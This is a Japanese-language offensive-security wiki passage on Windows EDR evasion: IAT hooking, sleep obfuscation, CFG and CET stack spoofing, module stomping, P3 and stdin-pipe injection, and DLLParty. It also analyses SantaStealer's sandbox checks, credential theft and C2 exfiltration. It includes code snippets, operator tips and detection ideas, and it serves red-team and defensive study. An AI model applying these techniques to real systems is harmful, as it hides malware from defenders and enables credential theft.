- CreateProcessA/Wをラップすることで、コールスタックベースの検知を回避しながら、プロセス起動を伴う侵害後コマンドを確実に使用できます。

IATフックの最小構成例（x64 C/C++の擬似コード）
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
説明
- 再配置／ASLRの後、インポートを初めて使用する前にパッチを適用します。TitanLdr/AceLdrのようなリフレクティブローダーは、読み込まれたモジュールのDllMain内でフックを行う方法を示しています。
- ラッパーは小さく、PICとして安全に保ちます。パッチ適用前に取得した元のIAT値、またはLdrGetProcedureAddressを使って実際のAPIを解決します。
- PICにはRW → RXの遷移を使用し、書き込み可能かつ実行可能なページを残さないようにします。

コールスタックスプーフィングのスタブ
- Draugr風のPICスタブは、無害なモジュール内を指す戻りアドレスで偽の呼び出しチェーンを構築し、実際のAPIへ移行します。
- これにより、Beacon／BOFから機密性の高いAPIへの呼び出しに、正規のスタックを期待する検知を回避できます。
- スタック切断／スタック縫合の手法と組み合わせて、APIプロローグの前に想定されるフレーム内へ着地させます。

運用への統合
- リフレクティブローダーをpost‑ex DLLの先頭に追加し、DLLの読み込み時にPICとフックが自動的に初期化されるようにします。
- Aggressorスクリプトを使って対象APIを登録すると、コードを変更せずにBeaconとBOFが同じ回避経路の恩恵を透過的に受けられます。

検知／DFIRに関する考慮事項
- IATの整合性：イメージ外（ヒープ／匿名領域）のアドレスに解決されるエントリ、およびインポートポインターの定期的な検証。
- スタックの異常：ロード済みイメージに属さないリターンアドレス、イメージ外のPICへの突然の遷移、RtlUserThreadStartの祖先関係の不整合。
- ローダーのテレメトリー：プロセス内でのIATへの書き込み、インポートサンクを変更する早期のDllMain処理、読み込み時に予期せず作成されるRX領域。
- イメージ読み込みの回避：LoadLibrary*をフックする場合は、メモリマスキングイベントと相関する、自動化／CLRアセンブリの不審な読み込みを監視します。

関連する構成要素と例
- 読み込み中にIATパッチを適用するリフレクティブローダー（例：TitanLdr、AceLdr）
- メモリマスキングフック（例：simplehook）とスタック切断型PIC（stackcutting）
- PICのコールスタックスプーフィングスタブ（例：Draugr）


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>インポート時のIATフック＋スリープ難読化（Crystal Palace/PICO）

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>常駐PICOを介したインポート時のIATフック

リフレクティブローダーを制御できる場合、ローダーの`GetProcAddress`ポインターを、まずフックを確認するカスタムリゾルバーに置き換えることで、`ProcessImports()`の実行**中に**インポートをフックできます。<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- 一時的なローダーPICが自身を解放した後も存続する**常駐PICO**（永続的なPICオブジェクト）を構築します。
- ローダーのインポートリゾルバーを上書きする`setup_hooks()`関数をエクスポートします（例：`funcs.GetProcAddress = _GetProcAddress`）。
- `_GetProcAddress`では序数インポートをスキップし、`__resolve_hook(ror13hash(name))`のようなハッシュベースのフック検索を使用します。フックが存在する場合はそれを返し、存在しない場合は本来の`GetProcAddress`に委譲します。
- Crystal Palaceの`addhook "MODULE$Func" "hook"`エントリを使って、リンク時にフック対象を登録します。フックは常駐PICO内にあるため、有効な状態を保ちます。

これにより、読み込み後にロード済みDLLのコードセクションへパッチを適用することなく、**インポート時のIATリダイレクト**が実現します。

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>対象がPEBウォークを使う場合にフック可能なインポートを強制する

インポート時のフックが発動するのは、その関数が対象のIATに実際に含まれている場合のみです。モジュールがPEBウォークとハッシュを使ってAPIを解決する場合（インポートエントリがない場合）は、ローダーの`ProcessImports()`経路で認識されるよう、実際のインポートを強制します。

- ハッシュ化されたエクスポート解決（例：`GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`）を、`&WaitForSingleObject`のような直接参照に置き換えます。
- コンパイラーはIATエントリを出力するため、リフレクティブローダーがインポートを解決する際にインターセプトできます。

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>`Sleep()`をパッチせずにEkko方式でスリープ／アイドル状態を難読化する

`Sleep`をパッチする代わりに、インプラントが使用する**実際の待機／IPCプリミティブ**（`WaitForSingleObject(Ex)`、`WaitForMultipleObjects`、`ConnectNamedPipe`）をフックします。長時間待機する場合は、Ekko方式の難読化チェーンで呼び出しをラップし、アイドル中にメモリ内イメージを暗号化します。<sup>[[31]](#references)[[27]](#references)</sup>

- `CreateTimerQueueTimer`を使って一連のコールバックをスケジュールし、加工した`CONTEXT`フレームを指定して`NtContinue`を呼び出します。
- 一般的なチェーン（x64）：イメージを`PAGE_READWRITE`に設定 → マップ済みイメージ全体に対して`advapi32!SystemFunction032`でRC4暗号化 → ブロッキング待機を実行 → RC4で復号 → PEセクションを走査して**セクションごとのアクセス許可を復元** → 完了を通知します。
- `RtlCaptureContext`でテンプレートとなる`CONTEXT`を取得し、複数のフレームに複製して、各ステップを呼び出せるようにレジスタ（`Rip/Rcx/Rdx/R8/R9`）を設定します。

運用上の詳細：長時間待機では「成功」（例：`WAIT_OBJECT_0`）を返し、イメージがマスクされている間も呼び出し元が処理を続行できるようにします。この手法により、アイドル期間中はスキャナーからモジュールを隠し、従来の「`Sleep()`をパッチする」パターンの検出を回避できます。

検出のアイデア（テレメトリベース）
- `CreateTimerQueueTimer`のコールバックが`NtContinue`を指すバースト。
- 大きな連続したイメージサイズのバッファーに対する`advapi32!SystemFunction032`の使用。
- 広範囲に対する`VirtualProtect`の呼び出し後、セクションごとのアクセス許可を独自に復元する動作。

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>スリープ難読化ガジェットの実行時CFG登録

CFGが有効なターゲットでは、`jmp [rbx]`や`jmp rdi`のような関数途中のガジェットへの最初の間接ジャンプで、通常は`STATUS_STACK_BUFFER_OVERRUN`が発生してプロセスがクラッシュします。これは、そのガジェットがモジュールのCFGメタデータに含まれていないためです。強化されたプロセス内でEkko／Kraken方式のチェーンを維持するには：<sup>[[30]](#references)</sup>

- チェーンで使用するすべての間接分岐先を`NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)`と`CFG_CALL_TARGET_VALID`エントリで登録します。
- ロード済みイメージ（`ntdll`、`kernel32`、`advapi32`）内のアドレスでは、`MEMORY_RANGE_ENTRY`は**イメージベース**から開始し、**イメージ全体のサイズ**をカバーする必要があります。
- 手動マッピングされた領域／PIC領域／改ざんされた領域では、代わりに**割り当てベース**と割り当てサイズを使用します。
- ディスパッチガジェットだけでなく、間接的に到達するエクスポート（`NtContinue`、`SystemFunction032`、`VirtualProtect`、`GetThreadContext`、`SetThreadContext`、待機／イベント関連のシステムコール）や、間接分岐先となる攻撃者制御下の実行可能セクションも登録します。

これにより、ROP／JOP方式のスリープチェーンは「CFGが無効なプロセスでしか動作しない」ものから、`explorer.exe`、ブラウザー、`svchost.exe`など、`/guard:cf`を有効にしてコンパイルされた他のエンドポイントでも再利用可能なプリミティブへと変わります。

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>スリープ中のスレッド向けCET対応スタック偽装

`CONTEXT`全体の置き換えは目立ちやすく、CETシャドウスタック搭載システムでは、偽装した`Rip`がハードウェアシャドウスタックと一致していなければならないため、問題が発生することがあります。より安全なスリープマスキングの手法は次のとおりです。<sup>[[30]](#references)</sup>

- 同じプロセス内の別のスレッドを選び、`NtQueryInformationThread`を使って`NT_TIB`／TEBのスタック境界（`StackBase`、`StackLimit`）を読み取ります。
- 現在のスレッドの実際のTEB／TIBをバックアップします。
- 実際のスリープ状態のコンテキストを`GetThreadContext`で取得します。
- 偽装コンテキストには実際の`Rip`だけを**コピー**し、偽装した`Rsp`/スタック状態はそのまま維持します。
- スリープ中に、偽装スレッドの`NT_TIB`を現在のTEBにコピーし、スタックウォーカーが正当なスタック範囲内で巻き戻しを行うようにします。
- 待機が終わったら、元のTIBとスレッドコンテキストを復元します。

これにより、CETと整合する命令ポインターを維持しつつ、TEBのスタックメタデータを信頼して巻き戻しを検証するEDRスタックウォーカーを欺きます。

### <span class="translation-source-anchor" id="apc-based-alternative-kraken-mask"></span>APCベースの代替手法：Kraken Mask

タイマーキューによるディスパッチのシグネチャが目立ちすぎる場合は、キューイングしたAPCを使い、サスペンド状態のヘルパースレッドから同じスリープ・暗号化・偽装・復元の手順を実行できます。<sup>[[27]](#references)</sup>

- エントリーポイントを`NtTestAlert`にしてヘルパースレッドを作成します。
- `NtQueueApcThread`で準備済みの`CONTEXT`フレーム/APCをキューに登録し、`NtAlertResumeThread`で処理します。
- 既定の64 KBスレッドスタックを使い果たさないよう、チェーンの状態はヘルパースタックではなくヒープに保存します。
- `NtSignalAndWaitForSingleObject`を使って、開始イベントへのシグナル送信とブロックをアトミックに行います。
- スタックが半端に復元された状態をスキャナーに検出される競合時間を短縮するため、TIB/コンテキストを復元する前にメインスレッドをサスペンドします（`NtSuspendThread` → 復元 → `NtResumeThread`）。

これにより、同じRC4マスキングとスタック偽装の目的を維持しながら、`CreateTimerQueueTimer` + `NtContinue`のシグネチャをヘルパースレッド/APCのシグネチャに置き換えます。

その他の検出アイデア
- スリープ、待機、またはAPCディスパッチの直前に`NtSetInformationVirtualMemory`と`VmCfgCallTargetInformation`を使用する。
- `WaitForSingleObject(Ex)`、`NtWaitForSingleObject`、`NtSignalAndWaitForSingleObject`、または`ConnectNamedPipe`の前後で`GetThreadContext`/`SetThreadContext`を呼び出す。
- `NtQueryInformationThread`の後、現在のスレッドのTEB/TIBのスタック境界に直接書き込む。
- `NtQueueApcThread`/`NtAlertResumeThread`のチェーンを使い、`SystemFunction032`、`VirtualProtect`、またはセクション権限の復元ヘルパーに間接的に到達する。
- 署名済みモジュール内で、`jmp [rbx]`（`FF 23`）や`jmp rdi`（`FF E7`）などの短いガジェットシグネチャをディスパッチのピボットとして繰り返し使用する。


## <span class="translation-source-anchor" id="precision-module-stomping"></span>精密なモジュールスタンピング

モジュールスタンピングでは、明らかに目立つプライベート実行可能メモリを割り当てたり、新たな使い捨てDLLを読み込んだりする代わりに、**対象プロセス内にすでにマッピングされているDLLの`.text`セクション**からペイロードを実行します。上書き先には、プロセスが引き続き必要とするコードパスを破損させずに、そのコード領域でペイロードを収容できる**読み込み済みのディスクバックイメージ**を選びます。<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="reliable-target-selection"></span>信頼性の高いターゲット選定

`uxtheme.dll`や`comctl32.dll`などの一般的なモジュールを安易にスタンピングするのは危険です。DLLがリモートプロセスに読み込まれていない場合があり、コード領域が小さすぎるとプロセスがクラッシュするためです。より信頼性の高い手順は次のとおりです。

1. ターゲットプロセスのモジュールを列挙し、すでに読み込まれている DLL の**名前のみのインクルードリスト**を作成します。
2. まずペイロードをビルドし、その**正確なバイトサイズ**を記録します。
3. ディスク上の候補 DLL をスキャンし、PE セクションの **`.text` `Misc_VirtualSize`** とペイロードサイズを比較します。これは、実行可能セクションが**メモリにマップされたとき**のサイズを示すため、ファイルサイズよりも重要です。
4. **エクスポートアドレステーブル（EAT）** を解析し、エクスポート関数の RVA をストンプ開始オフセットとして選択します。
5. **影響範囲**を計算します。ペイロードが選択した関数の境界を超えると、メモリ上でその後ろに配置されている隣接エクスポートが上書きされます。

実際によく見られる代表的な偵察・選択用ヘルパー：

```cmd
list-process-dlls.exe -p <PID> -n -o c:\payloads\modules.txt
python find-stompable-dlls.py -d c:\Windows\System32 -i c:\payloads\modules.txt <payload_size>
python dump-exports.py -f <dll_path>
python blast-radius.py -f <dll_path> -fnc <export_name> -s <payload_size>
```

運用上の注意
- `LoadLibrary`や予期しないイメージ読み込みのテレメトリを避けるため、リモートプロセスに**すでに読み込まれている** DLL を優先します。
- ターゲットアプリケーションによって実行される頻度が低いエクスポートを優先します。そうしないと、スレッド作成の前後に通常のコードパスがストンプされたバイト列に到達する可能性があります。
- 大きなインプラントでは、インジェクターのソース内でバッファ全体を正しく表現するため、シェルコードの埋め込み方法を文字列リテラルから**バイト配列／波括弧付き初期化子**に変更する必要があることがよくあります。

検出のアイデア
- より一般的なプライベート RWX/RX 割り当てではなく、**イメージにバックされた実行可能ページ**（`MEM_IMAGE`、`PAGE_EXECUTE*`）へのリモート書き込み。
- メモリ上のバイト列がディスク上のバックアップファイルと一致しなくなったエクスポートのエントリポイント。
- 先頭バイトが最近変更された、正規 DLL エクスポート内から実行を開始するリモートスレッドやコンテキストの切り替え。
- DLL の`.text`ページに対する不審な`VirtualProtect(Ex)`／`WriteProcessMemory`の呼び出しが、スレッド作成に続くシーケンス。

## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>プロセスパラメーター汚染（P3）

プロセスパラメーター汚染（P3）は、従来のリモート書き込み経路（`VirtualAllocEx` + `WriteProcessMemory`）を回避する**プロセスインジェクション／EDR 回避**手法です。実行中のターゲットにバイト列をコピーする代わりに、Windows が子プロセス内に`CreateProcessW`の起動パラメーターの一部を**コピー**し、`PEB->ProcessParameters`内部に格納する仕組みを悪用します。 (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>`CreateProcessW`によってコピーされる、汚染可能なキャリア

利用可能なキャリアは次のとおりです。

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment`（`CREATE_UNICODE_ENVIRONMENT`を指定）→ `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

実用上のキャリアの制約：

- `CreateProcessW`では、`lpCommandLine`が**書き込み可能なメモリ**を指している必要があります。また、終端のヌル文字を含めて**32,767 Unicode 文字**が上限です。
- `lpEnvironment`には、連続する`NAME=VALUE\0`文字列と、最後に追加の`\0`を含む Unicode 環境ブロックを指定する必要があります。
- `lpReserved`は公式に予約されているため、`ShellInfo`のマッピングは、安定した文書化済みの契約ではなく、実装の詳細として扱う必要があります。

これにより、通常のプロセス作成が**ペイロード転送プリミティブ**になります。オペレーターは攻撃者が制御する起動データを使って子プロセスを作成し、Windowsにプロセス間コピーを実行させます。

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>リモート書き込みAPIを使わないリモート参照フロー

子プロセスの作成後、**読み取り専用**のプリミティブを使ってコピーされたバッファーを特定します。

1. `NtQueryInformationProcess(ProcessBasicInformation)` → `PROCESS_BASIC_INFORMATION.PebBaseAddress`を取得
2. リモートの`PEB`を読み取る
3. `PEB.ProcessParameters`をたどる
4. `RTL_USER_PROCESS_PARAMETERS`を読み取る
5. 選択したポインターを使用する：
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

最小限のフロー：

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>コピーされたパラメーターバッファーの実行

コピーされたパラメーター領域は通常`RW`であり、実行可能ではありません。よく使われるP3チェーンは次のとおりです。

1. プロセスを通常どおり作成する（中断状態にしない）
2. `NtProtectVirtualMemory` / `VirtualProtectEx`で、選択したパラメーターページを実行可能にする
3. `PROCESS_INFORMATION`ですでに返されているメインスレッドのハンドルを再利用する
4. `NtSetContextThread`で実行をリダイレクトする（`CONTEXT_CONTROL`を指定して`RIP`を上書き）

従来のスレッドハイジャックの手順とは異なり、これは`SuspendThread` / `ResumeThread`を**必要としません**。返されたメインスレッドのハンドルに対して、コンテキストを直接変更できます。

これにより、インジェクションの監視でよく対象となる複数のAPIを回避できます。

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- 多くの場合、`SuspendThread` / `ResumeThread`も対象になります

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>ヌルバイトの制約と段階的なシェルコード

3つのキャリアはいずれも**文字列または文字列に類するデータ**であるため、`0x00`を含む生のペイロードは転送中に切り詰められます。実用的な回避策は、実行時に定数を再構築してから任意の第2段階を読み込む**ヌルバイトを含まない第1段階**を使うことです。

シンプルな方法として、XORベースで定数を合成できます。

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

これにより、転送するパラメーターにヌルバイトを埋め込まずに、第1段階でスタック文字列、API引数、DLLパス、または第2段階のシェルコードローダーを構築できます。

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>第1段階からのスタックベースのAPI呼び出し

最初のステージで `LoadLibraryA` などの API を呼び出す必要がある場合、次のようにできます。

- 文字列／バッファーを対象プロセスのスタックにプッシュする
- **32 バイトの x64 シャドウ領域**を確保する
- `RCX`、`RDX`、`R8`、`R9` に定数または `RSP` 相対ポインターを設定する
- 呼び出しの前に `RSP` を**16 バイト境界に整列**させておく

続いて、第 2 ステージをスタックから `PAGE_READWRITE` のメモリ領域にコピーし、`VirtualProtect` で `PAGE_EXECUTE_READ` に変更してからジャンプできます。これにより、RWX 領域の直接確保を回避できます。

### <span class="translation-source-anchor" id="detection-ideas"></span>検出のアイデア

著者らが挙げている、有望な検出ポイント：

- `VirtualProtectEx` / `NtProtectVirtualMemory` によって**プロセスパラメーターのページを実行可能にする**
- その保護属性の変更後に `SetThreadContext` / `NtSetContextThread` を呼び出す
- `PEB` をリモートから読み取り、続いて `RTL_USER_PROCESS_PARAMETERS` を読み取る
- プロセスの作成時に、通常より著しく長い、またはエントロピーの高い `lpCommandLine`、`lpEnvironment`、`STARTUPINFO.lpReserved` の値を設定する

### <span class="translation-source-anchor" id="notes"></span>説明

- P3 は**プロセス間転送の手法**であり、それ単独で実行を実現するプリミティブではありません。コピーしたパラメーターには、実行権限への変更と実行先を切り替える方法が別途必要です。
- `RtlCreateProcessReflection` / Dirty Vanity も著者らは検討しましたが、内部で `NtWriteVirtualMemory` や `NtCreateThreadEx` といった疑わしいプリミティブを呼び出すため、採用しませんでした。

スレッドの説明を介して**既存の** Windows プロセスにペイロードを送り込み、その後、待機中のスレッドの戻りアドレスを乗っ取る方法については、[スレッド名を使った呼び出しと待機中スレッドの乗っ取り](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md)を参照してください。

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>コンソールの STDIN パイプへのインジェクション

対話型コンソールの子プロセスも、**ペイロード転送のプリミティブ**として利用できます。インジェクターは子プロセスの標準入力をパイプにリダイレクトし、マーカーに続けてシェルコードを送信します。コンソールプログラムがデータを自身のプライベートメモリに読み込んだ後、インジェクターはそのバッファーを見つけて実行可能にし、子スレッドの実行先をそこへ変更します。これにより `VirtualAllocEx` と `WriteProcessMemory` を回避できますが、一般的な EDR 回避ではなく、あくまでプロセスインジェクションです。<sup>[[41]](#references)</sup>

「名前付きパイプ」と説明されていますが、参考実装が呼び出すのは `CreatePipe` であり、作成されるのは**匿名パイプ**です。Windows は内部的には、匿名パイプを一意の名前を持つパイプオブジェクトとして実装しています。しかし、この PoC は `\\.\pipe\<name>` パスを指定せず、`CreateNamedPipe` も呼び出しません。既定のセキュリティ記述子を使って継承可能なハンドルを作成し、読み取りハンドルを `STARTUPINFO.hStdInput` に設定して、`STARTF_USESTDHANDLES` を指定したうえで、ハンドルの継承を有効にして新しい子プロセスを起動します。したがって、このPoCは提供されたコンソール実行ファイルを起動します。既存のプロセスにそのパイプを接続するわけではありません。<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>参考ワークフロー

実装では、次の手順を使用します。<sup>[[41]](#references)</sup>

1. 子プロセスの`STDIN`と`STDOUT`用に匿名パイプのペアを作成します。親側の2つのハンドルの継承を無効にし、プロセス作成後、親プロセス内にある子側ハンドルの複製を閉じます。
2. `netsh.exe`や`nslookup.exe`などの対話型実行ファイルを`CREATE_NEW_CONSOLE`で起動します。子プロセスはリダイレクトされた標準ハンドルを継承します。
3. 親側の`STDIN`ハンドルを通じて`WriteFile`を使い、バイナリデータ全体を`rawData`配列から送信します。コンソールプログラムはバイト列を読み込み、そのコピーを自身のプライベートなコミット済み領域の1つに残します。
4. `VirtualQueryEx`で子プロセスのアドレス空間を走査し、候補となる`MEM_PRIVATE`領域を`ReadProcessMemory`で読み取って、`rawData`の先頭にあるマーカーを検索します。
5. 見つかったバッファの保護属性を、`VirtualProtectEx`で`PAGE_EXECUTE_READWRITE`に変更します。
6. メインスレッドを特定して一時停止し、`NtSetContextThread`で`RIP`に`found_address + 0x19`を設定してから、スレッドを再開します。

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

提供された実装はx64専用です。`CONTEXT.Rip`を書き換え、埋め込みペイロードにもx64シェルコードを使用します。`rawData`は25バイトのマーカーで始まるため、実行可能なバイト列は16進オフセット`0x19`から始まります。ペイロードを置き換える場合は、このレイアウトを維持するか、マーカー、検索ベクトル、配列サイズ、実行オフセットをまとめて更新してください。ソースコードのコメントには、`0x0A`、`0x0D`、`0x1A`も不正な文字として記載されています。このワークフローでは、子プロセスのトークンや特権は変更しません。<sup>[[41]](#references)</sup>

小規模なネイティブヘルパーやペイロードのコンパイルパターンについては、[Windows C Payloads](windows-local-privilege-escalation/windows-c-payloads.md)を参照してください。

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>シェルコードを使わないスレッドプールコールバックDLLインジェクション（DLLParty）

DLLPartyはPoolParty方式のスレッドプールインジェクションを応用し、コールバックスタブを注入して実行するのではなく、既存のターゲットワーカーに`LoadLibraryA`を呼び出させます。ディスパッチの仕組みには、ターゲットのプールのI/O完了ポートにキューイングされた`TP_DIRECT`完了通知を使用します。これはプロセスのアクセス許可を回避するものではありません。PoCは`OpenProcess(PROCESS_ALL_ACCESS)`を呼び出し、読み書き可能なターゲットメモリに加えて、複製可能なワーカーファクトリと完了ポートのハンドルを必要とします。<sup>[[46]](#references)[[47]](#references)</sup>

Windows x64では、ワーカーはスタック上に確保された`TP_CALLBACK_INSTANCE`へのポインターを、最初のコールバック引数である`RCX`に渡します。`LoadLibraryA`は、同じポインターを`LPCSTR`として解釈します。検証した経路では、`TppWorkerThread`は`RSP+0x178`にポインターを構築し、そのオブジェクトへの最初の通常の書き込みは`RSP+0x1d0`で行われます。そのため、この0x58バイトのプレフィックスに収まるヌル終端DLLパスであれば、ディスパッチ前に上書きされることなくインスタンスの先頭に配置できます。これは特定のビルドで確認された挙動であり、文書化されたWindows ABIの保証ではありません。<sup>[[46]](#references)[[47]](#references)</sup>

参考ワークフローは次のとおりです。<sup>[[46]](#references)[[47]](#references)</sup>

1. `NtQuerySystemInformation(SystemHandleInformation)`でターゲットのハンドルを列挙し、オブジェクトの種類を照会して`TpWorkerFactory`を特定します。ワーカーファクトリのハンドルを複製して`WorkerFactoryBasicInformation`を照会します。`StartParameter`からリモートの`TP_POOL`を取得できます。`TotalWorkerCount == 0`のファクトリはスキップします。
2. `TP_POOL.CompletionPort`を読み取り、プールの非公開ワーカーリストをたどります。テスト対象のWindows 10 19045 x64ビルド（`ntdll.dll 10.0.19041.4842`）では、リストの先頭は`pool+0x60`にあり、各リンクは`worker+0x10`にあります。そのため、コールバックインスタンスのスロット`worker+0x38`は`link+0x28`と一致します。このPoCは、ポインターのアラインメント、リンクの相互参照、プールの所有関係、ゼロではないスレッドID、ノードの重複、リスト先頭の安定性を確認します。
3. キューに入れられた完了通知はどのワーカーによっても処理される可能性があるため、回収した**すべて**のワーカースロットにDLLパスを書き込みます。書き込み可能なターゲットメモリに、`Callback = LoadLibraryA`を設定した`TP_DIRECT`を配置します。このPoCは`VirtualAllocEx`の代わりに、ワーカースタック上の`last_slot-0x500`を使います。このオフセットは実験的なものであり、アクティブなスタックデータと衝突しないようにする必要があります。
4. ターゲットの完了ポートハンドルを複製し、`ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`を呼び出します。リモートの`TP_DIRECT`アドレスが完了キーになります。既存のワーカーが、上書きされたコールバックインスタンスポインターを使って`LoadLibraryA`を呼び出し、ターゲットからアクセス可能なDLLを読み込みます。

このPoCはターゲットPID（`DLLParty.exe <target_pid>`）を受け取り、`DLLParty.cpp`内のハードコードされたDLLパスを使います。x64実行ファイルをビルドする前に、ターゲットからアクセスできるパスを設定してください。また、リモートコールバックとして自プロセスの`LoadLibraryA`アドレスを使うため、そのアドレスがターゲットでも有効であることを前提としています。このコードは、パスの長さが0x58バイトのプレフィックス内に収まるかどうかや、ワーカーの走査でスロットが見つかる前に最後の要素をインデックス指定していないかを確認しません。ターゲットのビルドに合わせて、非公開オフセット、スタックレイアウト、書き込み可能領域を再検証してください。`CreateRemoteThreadEx`、シェルコード、`VirtualAllocEx`を使わなくても、プロセス間の書き込みやDLL読み込みのテレメトリはなくなりません。<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>ファイルレス回避と認証情報窃取におけるSantaStealerの手口

SantaStealer（別名BluelineStealer）は、最新の情報窃取型マルウェアがAV回避、解析対策、認証情報へのアクセスを単一のワークフローに組み込む様子を示しています。<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>キーボードレイアウトによる実行制限とサンドボックス遅延

- 設定フラグ（`anti_cis`）は、`GetKeyboardLayoutList`を使ってインストール済みのキーボードレイアウトを列挙します。キリル文字のレイアウトが見つかると、サンプルは空の`CIS`マーカーを作成して終了し、窃取モジュールの実行前に停止します。これにより、対象外のロケールでは決して動作せず、ハンティング用の痕跡だけを残します。

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>多層的な`check_antivm`ロジック

- バリアントAはプロセスリストを走査し、各名前を独自のローリングチェックサムでハッシュ化して、デバッガーやサンドボックスの埋め込みブロックリストと照合します。コンピューター名にも同じチェックサム処理を繰り返し、`C:\analysis`などの作業ディレクトリも確認します。
- バリアントBはシステムプロパティ（プロセス数の下限、直近の稼働時間）を調べ、`OpenServiceA("VBoxGuest")`を呼び出してVirtualBoxの追加機能を検出し、スリープの前後でタイミングを確認してシングルステップ実行を検知します。いずれかに該当すると、モジュールの起動前に中断します。

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>ファイルレスのヘルパーとChaCha20二重処理によるリフレクティブ読み込み

- メインのDLL/EXEにはChromiumの認証情報ヘルパーが埋め込まれており、ディスクにドロップするか、メモリ上に手動マッピングします。ファイルレスモードでは、ヘルパー自身がインポートと再配置を解決するため、ヘルパーの痕跡は書き込まれません。
- このヘルパーは、2つの32バイト鍵と12バイトのノンスを使い、ChaCha20で二重に暗号化された第2段階のDLLを保持します。2回の処理を終えると、`LoadLibrary`を使わずにこのデータをリフレクティブに読み込み、[ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)由来のエクスポート`ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup`を呼び出します。<sup>[[25]](#references)</sup>
- ChromElevatorのルーチンは、直接システムコールを用いたリフレクティブなプロセス・ホロウイングで稼働中のChromiumブラウザーにインジェクトし、AppBound Encryptionの鍵を引き継ぎ、ABEによる強化にもかかわらず、SQLiteデータベースからパスワード、Cookie、クレジットカード情報を直接復号します。


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>モジュール式のメモリ内収集と、チャンク化したHTTPによるデータ窃取

- `create_memory_based_log`は、グローバルな関数ポインターテーブル`memory_generators`を反復し、有効なモジュール（Telegram、Discord、Steam、スクリーンショット、ドキュメント、ブラウザー拡張機能など）ごとにスレッドを1つ生成します。各スレッドは共有バッファーに結果を書き込み、約45秒のjoin待機後にファイル数を報告します。
- 完了すると、静的リンクされた`miniz`ライブラリで`%TEMP%\\Log.zip`としてすべてがZIP圧縮されます。`ThreadPayload1`はその後15秒間スリープし、HTTP POST経由でアーカイブを10 MBのチャンクに分けて`http://<C2>:6767/upload`に送信します。ブラウザーの`multipart/form-data`境界（`----WebKitFormBoundary***`）を偽装します。各チャンクには`User-Agent: upload`、`auth: <build_id>`、任意の`w: <campaign_tag>`が追加され、最後のチャンクには`complete: true`が付加されるため、C2は再構成が完了したことを認識できます。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [高度な回避技法：精密なモジュールストンピング](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – ブログ](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
